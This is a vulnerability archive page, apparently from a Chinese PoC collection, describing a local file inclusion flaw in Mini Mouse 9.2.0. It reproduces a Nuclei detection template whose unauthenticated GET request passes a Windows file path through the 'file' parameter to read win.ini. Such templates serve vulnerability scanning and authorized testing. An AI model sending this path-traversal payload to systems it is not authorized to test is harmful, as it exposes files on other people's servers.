---
title: 'minimouse-lfi: Mini Mouse 9.2.0 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Mini Mouse
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/minimouse-lfi.yaml
biupoc_url: https://poc.biu.life/ti/lWEHG6UivD2cIimgK8qHlFsh1XH1I_KZ8r0nOseriyCR9dcV9AEjneG5pp90tUn3wq3Gr-o4LNFT2TQRuaiZOdIS0RvCr9rhs74
references:
- https://www.exploit-db.com/exploits/49744
- https://www.exploit-db.com/exploits/49743
- https://www.vulncheck.com/advisories/mini-mouse-local-file-inclusion-path-traversal
- https://www.vulncheck.com/advisories/mini-mouse-remote-code-execution
- https://groups.google.com/g/alt.security/c/FHrPkZ_IlTg
- https://www.exploit-db.com/exploits/49747
- https://cxsecurity.com/issue/WLB-2021040034
---

# minimouse-lfi: Mini Mouse 9.2.0 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lWEHG6UivD2cIimgK8qHlFsh1XH1I_KZ8r0nOseriyCR9dcV9AEjneG5pp90tUn3wq3Gr-o4LNFT2TQRuaiZOdIS0RvCr9rhs74) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Mini Mouse
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Mini Mouse 9.2.0 is vulnerable to local file inclusion because it allows remote unauthenticated attackers to include and disclose the content of locally stored files via the 'file' parameter.

## PoC

```yaml
id: minimouse-lfi

info:
  name: Mini Mouse 9.2.0 - Local File Inclusion
  author: 0x_Akoko
  severity: high
  description: Mini Mouse 9.2.0 is vulnerable to local file inclusion because it allows remote unauthenticated attackers to include and disclose the content of locally stored files via the 'file' parameter.
  reference:
    - https://www.exploit-db.com/exploits/49744
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
    cvss-score: 7.5
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: lfi,edb,minimouse,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/file=C:%5CWindows%5Cwin.ini"

    matchers-condition: and
    matchers:
      - type: status
        status:
          - 200

      - type: word
        words:
          - "bit app support"
          - "fonts"
          - "extensions"
        condition: and
        part: body
# digest: 4a0a00473045022100ac2b4997f752660214d4738d5139a6821ad4a53912afbe73035d6f0b38cd1974022029d6e4823e78c75ae48567b91442957661cd715f99d5878ecbf27605e9ff880c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_minimouse-lfi-mini-mouse-9-2-0-local-file-inclusion.yaml`](../../pocs/2025/2025_minimouse-lfi-mini-mouse-9-2-0-local-file-inclusion.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/minimouse-lfi.yaml
- https://www.exploit-db.com/exploits/49744
- https://www.exploit-db.com/exploits/49743
- https://www.vulncheck.com/advisories/mini-mouse-local-file-inclusion-path-traversal
- https://www.vulncheck.com/advisories/mini-mouse-remote-code-execution
- https://groups.google.com/g/alt.security/c/FHrPkZ_IlTg
- https://www.exploit-db.com/exploits/49747
- https://cxsecurity.com/issue/WLB-2021040034
